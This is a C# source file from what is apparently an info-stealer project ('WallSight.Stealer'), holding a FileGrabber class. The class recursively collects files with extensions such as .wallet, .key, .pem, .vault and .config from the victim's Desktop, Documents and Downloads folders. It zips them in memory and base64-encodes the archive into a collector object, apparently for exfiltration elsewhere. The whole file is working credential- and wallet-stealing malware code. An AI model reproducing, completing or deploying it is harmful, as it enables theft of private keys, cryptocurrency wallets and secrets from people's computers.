using System.IO.Compression;

namespace WallSight.Stealer.Core;

public static class FileGrabber
{
    private static readonly string[] Extensions =
    {
        ".txt",
        ".log",
        ".cfg",
        ".conf",
        ".config",
        ".xml",
        ".json",
        ".wallet",
        ".key",
        ".pem",
        ".vault",
        ".dat",
        ".ps1",
    };

    private static readonly string[] TargetFolders =
    {
        Environment.GetFolderPath(Environment.SpecialFolder.Desktop),
        Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments),
        Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), "Downloads"),
    };

    private const long MaxFileSizeBytes = 5 * 1024 * 1024; // 5 MB

    public static void Extract()
    {
        try
        {
            var filePaths = new List<string>();

            foreach (var folder in TargetFolders)
            {
                if (!Directory.Exists(folder))
                    continue;

                foreach (var ext in Extensions)
                {
                    try
                    {
                        string[] found = Directory.GetFiles(
                            folder,
                            $"*{ext}",
                            SearchOption.AllDirectories
                        );
                        filePaths.AddRange(found);
                    }
                    catch (Exception ex)
                    {
                        Collector.GrabbedFilesErrors.Add(ex.Message);
                    }
                }
            }

            if (filePaths.Count == 0)
                return;

            using var ms = new MemoryStream();
            using var archive = new ZipArchive(ms, ZipArchiveMode.Create, true);

            foreach (var fullPath in filePaths)
            {
                try
                {
                    var fi = new FileInfo(fullPath);
                    if (!fi.Exists || fi.Length == 0)
                        continue;

                    if (fi.Length > MaxFileSizeBytes)
                        continue;

                    string entryName = fi.Name;
                    var entry = archive.CreateEntry(entryName, CompressionLevel.Optimal);
                    using var entryStream = entry.Open();
                    using var fileStream = File.OpenRead(fullPath);
                    fileStream.CopyTo(entryStream);
                }
                catch (Exception ex)
                {
                    Collector.GrabbedFilesErrors.Add($"FileGrabber: {ex.Message}");
                }
            }

            if (ms.Length > 0)
            {
                Collector.GrabbedFiles = Convert.ToBase64String(ms.ToArray());
                Collector.GrabbedFilesCount = filePaths.Count;
            }
        }
        catch (Exception ex)
        {
            Collector.GrabbedFilesErrors.Add($"FileGrabber critical: {ex.Message}");
        }
    }
}
